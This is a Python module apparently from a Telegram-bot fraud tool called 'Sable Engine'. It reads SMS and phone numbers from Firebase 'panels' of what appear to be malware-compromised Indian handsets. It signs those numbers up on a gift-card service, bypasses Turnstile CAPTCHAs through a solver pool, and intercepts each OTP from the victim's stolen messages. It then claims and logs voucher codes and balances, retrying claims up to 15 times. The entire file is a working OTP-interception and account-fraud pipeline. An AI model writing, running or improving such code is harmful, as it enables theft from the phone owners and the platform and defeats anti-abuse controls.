"""The claim engine: panel scan → device → phone → OTP → claim.

Design notes:
  * one Engine instance owns the whole pipeline, the bot only calls into it;
  * every phone is attempted once per run and persisted in SQLite so a
    restart does not burn the same numbers again;
  * a device stops after its first successful claim (no point burning
    sibling numbers on the same handset);
  * every failure carries a status string, so stats and the DB stay honest.
"""

from __future__ import annotations

import json
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from dataclasses import dataclass, field
from typing import Any, Callable

from .claim import extract_claim
from .client import ApiError, WoohooClient
from .config import Config
from .firebase import Device, PanelReader
from .logbus import LogBus
from .solver import SolverError, SolverPool
from .store import Store
from .utils import clamp, human_age

Notifier = Callable[[str], None]


@dataclass
class Stats:
    processed: int = 0
    wins: int = 0
    fails: int = 0
    skipped: int = 0
    already: int = 0
    errors: int = 0
    numbers_seen: int = 0
    rounds: int = 0
    started_at: float = 0.0
    _lock: threading.Lock = field(default_factory=threading.Lock, repr=False)

    def bump(self, name: str, n: int = 1) -> None:
        with self._lock:
            setattr(self, name, getattr(self, name) + n)

    def reset(self) -> None:
        with self._lock:
            self.processed = self.wins = self.fails = 0
            self.skipped = self.already = self.errors = 0
            self.numbers_seen = self.rounds = 0
            self.started_at = time.time()

    def snapshot(self) -> dict[str, Any]:
        with self._lock:
            elapsed = time.time() - self.started_at if self.started_at else 0.0
            return {
                "processed": self.processed,
                "wins": self.wins,
                "fails": self.fails,
                "skipped": self.skipped,
                "already": self.already,
                "errors": self.errors,
                "numbers_seen": self.numbers_seen,
                "rounds": self.rounds,
                "elapsed": elapsed,
                "rate": (self.wins / elapsed * 3600) if elapsed > 0 else 0.0,
            }


class Engine:
    def __init__(self, cfg: Config, store: Store, log: LogBus,
                 solver: SolverPool | None = None,
                 reader: PanelReader | None = None,
                 notifier: Notifier | None = None):
        self.cfg = cfg
        self.store = store
        self.log = log
        self.solver = solver or SolverPool(cfg, store)
        self.reader = reader or PanelReader(cfg, log)
        self.notifier = notifier
        self.on_panel_done: Callable[[int, int, str, int], None] | None = None
        self.stats = Stats()

        self._running = threading.Event()
        self._thread: threading.Thread | None = None
        self._used: set[str] = set()
        self._used_lock = threading.Lock()
        self._device_locks: dict[str, threading.Lock] = {}
        self._device_mutex = threading.Lock()
        self._panel_fails: dict[str, int] = {}
        self._panel_cooldown: dict[str, float] = {}

    # ── lifecycle ────────────────────────────────────────────────────────
    @property
    def running(self) -> bool:
        return self._running.is_set()

    def start(self) -> bool:
        if self.running:
            return False
        self._running.set()
        self.stats.reset()
        self._used.clear()
        self.log.clear()
        self._thread = threading.Thread(target=self._loop, name="engine", daemon=True)
        self._thread.start()
        return True

    def stop(self) -> None:
        self._running.clear()

    def clear_used(self) -> int:
        with self._used_lock:
            n = len(self._used)
            self._used.clear()
        return n

    def run_once(self) -> dict[str, Any]:
        """Synchronous single pass — used by `cli.py run --once`."""
        self.stats.reset()
        self._running.set()
        self.log.clear()
        try:
            panels = list(self.store.get_settings().get("panels", []))
            self.stats.bump("rounds")
            for index, panel in enumerate(panels, 1):
                if not self._running.is_set():
                    break
                self._scan_panel(panel, index, len(panels))
        finally:
            self._running.clear()
        return self.stats.snapshot()

    # ── main loop ────────────────────────────────────────────────────────
    def _loop(self) -> None:
        self.log.info("engine up | workers={} | keys={}".format(
            self.store.get_settings()["workers"], len(self.solver.keys())))
        try:
            while self._running.is_set():
                panels = list(self.store.get_settings().get("panels", []))
                if not panels:
                    self.log.warn("no panels — add a firebase url first")
                    self._wait(5)
                    continue
                self.stats.bump("rounds")
                self.log.info("── round {} | {} panels".format(
                    self.stats.snapshot()["rounds"], len(panels)))
                active_panels = [
                    (idx, p) for idx, p in enumerate(panels, 1)
                    if not self._cooling(p)
                ]
                for idx, panel in active_panels:
                    if not self._running.is_set():
                        break
                    before_wins = self.stats.snapshot()["wins"]
                    self._run_round([(idx, panel)], len(panels))
                    after_wins = self.stats.snapshot()["wins"]
                    delta = after_wins - before_wins
                    # Remove finished panel so it is never re-scanned and never wastes solver balance
                    cur_panels = [p for p in self.store.get_settings().get("panels", []) if p != panel]
                    self.store.update_settings(panels=cur_panels)
                    if self.on_panel_done and (delta > 0 or idx % 10 == 0):
                        try:
                            self.on_panel_done(idx, len(panels), panel, delta)
                        except Exception:
                            pass
                if self._running.is_set():
                    delay = int(self.store.get_settings().get("round_delay", 30))
                    self.log.info("round complete | wins={} | next in {}s".format(
                        self.stats.snapshot()["wins"], delay))
                    self._wait(delay)
        except Exception as exc:  # noqa: BLE001 — never let the thread die silently
            self.log.error("engine crash: {}".format(exc))
        finally:
            self._running.clear()
            self.log.info("engine stopped | wins={} | fails={}".format(
                self.stats.snapshot()["wins"], self.stats.snapshot()["fails"]))

    def _wait(self, seconds: float) -> None:
        if seconds <= 0:
            return
        end = time.time() + seconds
        while self._running.is_set() and time.time() < end:
            time.sleep(min(0.5, max(0.05, end - time.time())))

    def _cooling(self, panel: str) -> bool:
        until = self._panel_cooldown.get(panel, 0)
        if until > time.time():
            return True
        return False

    def _collect_panel_devices(self, panel: str, index: int, total: int) -> list[Device]:
        settings = self.store.get_settings()
        label = self.reader.label(panel)
        self.log.info("[{}/{}] {}".format(index, total, label))
        max_age = int(settings.get("max_age_min", 90))
        try:
            all_devs = self.reader.devices(panel, max_age)
            devices = [d for d in all_devs if d.age_min is not None and 0 <= d.age_min <= max_age]
            if not devices and all_devs:
                self.log.info("{}: {} devices skipped (older than {}m)".format(label, len(all_devs), max_age))
        except Exception as exc:  # noqa: BLE001
            self.log.error("{}: {}".format(label, exc))
            devices = []

        if not devices:
            fails = self._panel_fails.get(panel, 0) + 1
            self._panel_fails[panel] = fails
            if fails >= 3:
                self._panel_cooldown[panel] = time.time() + 600
                self.log.warn("{}: cooling 10m after {} empty rounds".format(label, fails))
            return []
        self._panel_fails[panel] = 0

        self.store.remember_devices(panel, [
            (dev.client_id, phone, score, dev.age_min or 0.0)
            for dev in devices for phone, score in dev.phones
        ])
        return devices

    def _run_round(self, active_panels: list[tuple[int, str]], total_panels: int) -> None:
        if not active_panels:
            return
        settings = self.store.get_settings()
        ttl = int(settings.get("retry_ttl_min", 360))
        workers = clamp(int(settings["workers"]), 1, 500)

        panel_results: list[tuple[str, list[Device]]] = []
        if len(active_panels) > 1:
            with ThreadPoolExecutor(max_workers=min(8, len(active_panels))) as p_pool:
                fut_map = {
                    p_pool.submit(self._collect_panel_devices, p, idx, total_panels): p
                    for idx, p in active_panels
                }
                for fut in as_completed(fut_map):
                    p = fut_map[fut]
                    try:
                        devs = fut.result()
                        if devs:
                            panel_results.append((p, devs))
                    except Exception as exc:  # noqa: BLE001
                        self.log.error("panel fetch: {}".format(exc))
        else:
            idx, p = active_panels[0]
            devs = self._collect_panel_devices(p, idx, total_panels)
            if devs:
                panel_results.append((p, devs))

        tasks: list[tuple[Device, str, str]] = []
        seen_in_round: set[str] = set()
        for panel, devices in panel_results:
            for dev in devices:
                for phone, _ in dev.phones:
                    if phone in seen_in_round or self._is_used(phone):
                        continue
                    reason = self.store.should_skip(phone, ttl)
                    if reason:
                        self.stats.bump("skipped")
                        seen_in_round.add(phone)
                        continue
                    seen_in_round.add(phone)
                    tasks.append((dev, panel, phone))

        if not tasks:
            self.log.info("all numbers already handled across active panels")
            return

        self.log.info("queued {} numbers across {} panel(s) | {} workers".format(
            len(tasks), len(panel_results), workers))
        claimed_devices: set[str] = set()

        def run_task(dev: Device, panel: str, phone: str) -> None:
            if not self._running.is_set():
                return
            with self._device_mutex:
                if dev.client_id in claimed_devices:
                    return
            if not self._mark_used(phone):
                return
            status = self._process_phone(phone, dev, panel)
            if status == "claimed":
                with self._device_mutex:
                    claimed_devices.add(dev.client_id)

        with ThreadPoolExecutor(max_workers=workers) as pool:
            futures = [pool.submit(run_task, dev, panel, phone) for dev, panel, phone in tasks]
            for future in as_completed(futures):
                try:
                    future.result()
                except Exception as exc:  # noqa: BLE001
                    self.stats.bump("errors")
                    self.log.error("worker: {}".format(exc))

    # ── panel scan ───────────────────────────────────────────────────────
    def _scan_panel(self, panel: str, index: int, total: int) -> None:
        self._run_round([(index, panel)], total)

    def _is_used(self, phone: str) -> bool:
        with self._used_lock:
            return phone in self._used

    def _mark_used(self, phone: str) -> bool:
        with self._used_lock:
            if phone in self._used:
                return False
            self._used.add(phone)
            return True

    # ── phone ────────────────────────────────────────────────────────────
    def _process_phone(self, phone: str, device: Device, panel: str) -> str:
        self.stats.bump("numbers_seen")
        self.stats.bump("processed")
        self.log.info("👤 +91{} | {} | panel {}".format(
            phone, human_age(device.age_min), self.reader.label(panel)))

        client = WoohooClient(self.cfg, mobile=phone)
        try:
            client.create_user()
        except ApiError as exc:
            return self._fail(phone, panel, "create_fail", exc)

        try:
            solution = self.solver.solve_turnstile()
        except SolverError as exc:
            return self._fail(phone, panel, "solver_fail", exc)

        client.set_ua(solution["ua"])
        before = self.reader.snapshot(panel, device.client_id)

        try:
            client.send_otp(solution["token"])
        except ApiError as exc:
            message = str(exc).lower()
            if any(token in message for token in ("already", "registered", "exist")):
                self.stats.bump("already")
                self.store.record_attempt(phone, panel, "registered", str(exc)[:200])
                self.log.info("⏭ +91{} already registered".format(phone))
                return "registered"
            return self._fail(phone, panel, "send_fail", exc)

        def resend() -> None:
            retry = self.solver.solve_turnstile()
            client.set_ua(retry["ua"])
            client.send_otp(retry["token"], resend=True)

        codes = self._collect_otps(panel, device.client_id, before, resend)
        if not codes:
            self.stats.bump("fails")
            self.store.record_attempt(phone, panel, "no_otp", "otp not received")
            self.log.warn("⏳ +91{} no OTP in {}s".format(phone, self.cfg.otp_wait))
            return "no_otp"

        if not self._verify(client, phone, codes):
            self.stats.bump("fails")
            self.store.record_attempt(phone, panel, "verify_fail", "otp rejected")
            return "verify_fail"

        self.log.info("🔓 +91{} login ok".format(phone))
        details: dict[str, Any] = {}
        try:
            details = client.reward_details() or {}
        except (ApiError, ValueError) as exc:
            self.log.warn("+91{} reward_details err: {}".format(phone, str(exc)[:80]))

        body: Any = {}
        code, balance, link = extract_claim(body, details)

        if not (code or link):
            last_exc: ApiError | None = None
            for attempt in range(1, 16):
                try:
                    body = client.claim()
                    c, b, l = extract_claim(body, details)
                    if c: code = c
                    if b: balance = b
                    if l: link = l
                    if code or link:
                        break
                except ApiError as exc:
                    last_exc = exc
                    err_lower = str(exc).lower()
                    is_processing = (
                        "not ready yet" in err_lower
                        or "order_not_complete" in err_lower
                        or "processing" in err_lower
                    )
                    if is_processing and attempt < 15:
                        self.log.info("⏳ +91{} reward generating ({}/15)...".format(phone, attempt))
                        time.sleep(2.0)
                    else:
                        self.log.warn("+91{} claim api err: {}".format(phone, str(exc)[:80]))
                    try:
                        refreshed = client.reward_details() or {}
                        if refreshed:
                            details = refreshed
                            c, b, l = extract_claim(body, details)
                            if c: code = c
                            if b: balance = b
                            if l: link = l
                            if code or link or details.get("orderStatus") == "complete":
                                break
                    except Exception:
                        pass
                    if not is_processing:
                        break
            if not (code or link) and last_exc is not None:
                return self._fail(phone, panel, "claim_fail", last_exc)
        else:
            if not details.get("isClaimed") and details.get("orderStatus") != "complete":
                try:
                    body = client.claim()
                    c, b, l = extract_claim(body, details)
                    if c: code = c
                    if b: balance = b
                    if l: link = l
                except Exception:
                    pass

        added = self.store.add_voucher(
            phone, client.user_key or "", code, balance, link, panel, body, details)
        self.store.record_attempt(phone, panel, "claimed", code or "-")
        self.stats.bump("wins")
        self.log.info("🔥 +91{} WIN {} {}".format(phone, code or "-", balance or ""))
        self._notify(phone, code, balance, link, details, panel, duplicate=not added)
        return "claimed"

    def _verify(self, client: WoohooClient, phone: str, codes: list[str]) -> bool:
        for otp in codes[:3]:
            try:
                client.verify_otp(otp)
                return True
            except ApiError as exc:
                self.log.warn("otp {} rejected: {}".format(otp, str(exc)[:80]))
                if "attempt" not in str(exc).lower():
                    return False
            except ValueError:
                continue
        return False

    def _fail(self, phone: str, panel: str, status: str, exc: BaseException) -> str:
        self.stats.bump("fails")
        self.store.record_attempt(phone, panel, status, str(exc)[:300])
        self.log.error("+91{} {}: {}".format(phone, status, str(exc)[:120]))
        return status

    # ── OTP ──────────────────────────────────────────────────────────────
    def _collect_otps(self, panel: str, client_id: str, before: set[str],
                      resend_cb: Callable[[], None] | None) -> list[str]:
        settings = self.store.get_settings()
        wait = int(settings.get("otp_wait", self.cfg.otp_wait))
        resend_at = self.cfg.otp_resend_at
        deadline = time.time() + wait
        started = time.time()
        resend_done = False

        while time.time() < deadline and self._running.is_set():
            hits = self.reader.scan_new(panel, client_id, before)
            if hits:
                top = hits[0]
                if top.score >= 5:
                    self.log.info("📩 otp {} (score {})".format(top.code, top.score))
                    return [hit.code for hit in hits]
                # weak hit — give the real OTP a couple seconds to land
                time.sleep(2.0)
                better = self.reader.scan_new(panel, client_id, before)
                chosen = better or hits
                self.log.info("📩 otp {} (weak)".format(chosen[0].code))
                return [hit.code for hit in chosen]

            if (not resend_done and resend_cb and resend_at > 0
                    and time.time() - started > resend_at):
                resend_done = True
                try:
                    resend_cb()
                    self.log.info("🔁 otp resend")
                except (SolverError, ApiError) as exc:
                    self.log.warn("resend failed: {}".format(str(exc)[:80]))
            time.sleep(1.5)
        return []

    # ── manual / single flows ────────────────────────────────────────────
    def begin_manual(self, phone: str) -> WoohooClient:
        client = WoohooClient(self.cfg, mobile=phone)
        client.create_user()
        solution = self.solver.solve_turnstile()
        client.set_ua(solution["ua"])
        client.send_otp(solution["token"])
        return client

    def finish_manual(self, client: WoohooClient, phone: str, otp: str,
                      panel: str = "manual") -> dict[str, Any]:
        client.verify_otp(otp)
        details: dict[str, Any] = {}
        try:
            details = client.reward_details() or {}
        except (ApiError, ValueError):
            pass
        body: Any = {}
        code, balance, link = extract_claim(body, details)
        if not (code or link):
            try:
                body = client.claim()
                c, b, l = extract_claim(body, details)
                if c: code = c
                if b: balance = b
                if l: link = l
            except ApiError:
                try:
                    refreshed = client.reward_details() or {}
                    if refreshed:
                        details = refreshed
                        c, b, l = extract_claim(body, details)
                        if c: code = c
                        if b: balance = b
                        if l: link = l
                except Exception:
                    pass
        else:
            if not details.get("isClaimed") and details.get("orderStatus") != "complete":
                try:
                    body = client.claim()
                    c, b, l = extract_claim(body, details)
                    if c: code = c
                    if b: balance = b
                    if l: link = l
                except Exception:
                    pass

        added = self.store.add_voucher(
            phone, client.user_key or "", code, balance, link, panel, body, details)
        self.store.record_attempt(phone, panel, "claimed", code or "-")
        self.stats.bump("wins")
        self._notify(phone, code, balance, link, details, panel, duplicate=not added)
        return {"code": code, "balance": balance, "link": link,
                "details": details, "duplicate": not added}

    def auto_claim(self, phone: str, panel: str | None = None) -> str:
        """Find the device carrying `phone` and run the full pipeline."""
        panels = [panel] if panel else list(self.store.get_settings().get("panels", []))
        for candidate in panels:
            if not candidate:
                continue
            try:
                devices = self.reader.devices(candidate, self.cfg.max_age_min)
            except Exception:
                continue
            for device in devices:
                if any(phone == p for p, _ in device.phones):
                    self._running.set()
                    try:
                        return self._process_phone(phone, device, candidate)
                    finally:
                        self._running.clear()
        return "not_found"

    # ── panel inspection ─────────────────────────────────────────────────
    def inspect_panel(self, panel: str) -> dict[str, Any]:
        return self.reader.inspect(panel)

    def inspect_panels(self, panels: list[str] | None = None) -> list[dict[str, Any]]:
        targets = panels if panels is not None else list(
            self.store.get_settings().get("panels", []))
        out: list[dict[str, Any]] = []
        for panel in targets:
            try:
                out.append(self.reader.inspect(panel))
            except Exception as exc:  # noqa: BLE001
                out.append({"panel": panel, "label": self.reader.label(panel),
                            "ok": False, "error": str(exc)[:160]})
        return out

    # ── output ───────────────────────────────────────────────────────────
    def _notify(self, phone: str, code: str, balance: str, link: str,
                details: Any, panel: str, duplicate: bool = False) -> None:
        lines = [
            "🔥 <b>VOUCHER</b>{}".format(" (dup)" if duplicate else ""),
            "📱 <code>{}</code>".format(phone),
            "🎟 <code>{}</code>".format(code or "-"),
            "💰 <b>{}</b>".format(balance or "-"),
        ]
        if link:
            lines.append("🔗 <a href=\"{}\">giftcard link</a>".format(link))
        lines.append("🗂 <i>{}</i>".format(self.reader.label(panel)))
        if details:
            lines.append("<pre>{}</pre>".format(
                json.dumps(details, ensure_ascii=False)[:700]
                .replace("<", "&lt;").replace(">", "&gt;")))
        text = "\n".join(lines)
        try:
            with open(self.cfg.vouchers_txt, "a", encoding="utf-8") as fh:
                fh.write(text + "\n" + "=" * 40 + "\n")
            with open(self.cfg.claims_txt, "a", encoding="utf-8") as fh:
                fh.write("{} | {} | {} | {}\n".format(
                    phone, code or "-", balance or "-", link or "-"))
        except OSError:
            pass
        if self.notifier:
            try:
                self.notifier(text)
            except Exception:
                pass

    def dashboard(self) -> str:
        snap = self.stats.snapshot()
        raw_tail = "\n".join(self.log.tail(10)) or "..."
        tail = (
            raw_tail[-3200:]
            .replace("&", "&amp;")
            .replace("<", "&lt;")
            .replace(">", "&gt;")
        )
        state = "🟢 running" if self.running else "🔴 idle"
        return (
            "⚙️ <b>Sable Engine</b> — {}\n"
            "━━━━━━━━━━━━━━━━━━\n"
            "✅ wins <b>{}</b> · ❌ fails <b>{}</b> · ⏭ skip <b>{}</b>\n"
            "📱 seen <b>{}</b> · 🔁 rounds <b>{}</b> · ⏱ <b>{:.0f}s</b>\n"
            "🎟 total claims <b>{}</b> · 💰 <b>{:.0f}</b>\n"
            "━━━━━━━━━━━━━━━━━━\n"
            "<pre>{}</pre>"
        ).format(
            state, snap["wins"], snap["fails"], snap["skipped"],
            snap["numbers_seen"], snap["rounds"], snap["elapsed"],
            self.store.count_vouchers(), self.store.total_balance(),
            tail,
        )


__all__ = ["Engine", "Stats", "Notifier"]
